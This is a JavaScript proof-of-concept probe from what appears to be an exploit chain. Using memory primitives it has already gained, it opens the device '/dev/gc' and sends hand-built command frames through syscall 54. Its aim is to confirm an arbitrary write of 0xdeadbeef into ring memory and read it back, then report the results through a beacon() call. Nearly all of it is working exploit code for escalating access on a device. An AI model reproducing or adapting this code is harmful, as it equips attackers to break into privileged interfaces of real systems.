// probe345 — settle the frame execution model, then test the write again.
// Hypothesis: an injected block executes at the CLOSE (or next open), and a
// lone 0x40108129 READ only reads the oracle (r226e), it does not execute.
//   R1: FRAME COPY 0x28eb -> 0x226e, CLOSE
//   R2: READ only            -> 0x64de0005 if the close executed the copy
//   R3: FRAME WRITE 0xdeadbeef -> ring[0], CLOSE
//   R4: FRAME COPY ring[0] -> 0x226e, CLOSE
//   R5: READ only            -> 0xdeadbeef if the write landed
globalThis.POC_ROUNDS = 6;
globalThis.POC_QUIET = false;
const FRAME = 0xc0488131, READ = 0x40108129, CLOSE = 0xc0088133;
const RING_LO = 0x00044000, RING_HI = 0x000000f8;
let P = 0, F = 0, C = 0, ro = 0, fd = -1;
let v1 = 0, v2 = 0, wr = -2, fl = -2, cl = -2, e = -9;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function copyframe(src, ctrl, hi) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000);
  write32(F + 0x0c, ctrl || 0);
  write32(F + 0x10, src);
  write32(F + 0x14, hi || 0);
  write32(F + 0x18, 0x0000226e);
  write32(F + 0x1c, 0x00000000);
}
function writeframe() {
  zero(F);
  write32(F + 0x30, 0xc0021000);
  write32(F + 0x34, 0x80000000);
  write32(F + 0x38, 0x80000000);
  write32(F + 0x3c, 0x00000000);
  write32(F + 0x04, 0xc0033700);
  write32(F + 0x08, 0x00100500); // dst_sel=5 memory | WR_CONFIRM
  write32(F + 0x0c, RING_LO);
  write32(F + 0x10, RING_HI);
  write32(F + 0x14, 0xdeadbeef);
  write32(F + 0x18, 0x00000000);
  write32(F + 0x1c, 0x00000000);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const FR = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: tag });
  const RD = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: tag });
  const CL = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: tag });
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) { copyframe(0x28eb); return [FR('copyA'), CL('closeA'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 2) return [RD('readA'), { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 3) { writeframe(); return [FR('write'), CL('closeW'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 4) { copyframe(RING_LO, 0x00100002, RING_HI); return [FR('copyB'), CL('closeB'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  return [RD('readB'), { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  if (R === 0) { fd = v[1] === null ? -1 : Number(BigInt.asIntN(64, v[1])); return false; }
  if (R === 1) return false;
  if (R === 2) {
    v1 = Number((u64(ro) >> 8n) & 0xffffffffn);
    // re-read the ring[0] high VA word via a second copy later
    return false;
  }
  if (R === 3) { wr = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1])); cl = v[2] === null ? -2 : Number(BigInt.asIntN(64, v[2])); return false; }
  if (R === 4) return false;
  v2 = Number((u64(ro) >> 8n) & 0xffffffffn);
  try { e = read_uint32(read_memory(Number(BigInt.asIntN(64, v[v.length - 1])), 4, 'e'), 0); } catch (x) { e = -3; }
  return true;
}
function poc_finish() {
  const h = (x) => '0x' + (x >>> 0).toString(16);
  beacon('P345', `fd=${fd}|readA=${h(v1)}|write=${wr},${cl}|readB=${h(v2)}|e${e}`);
}
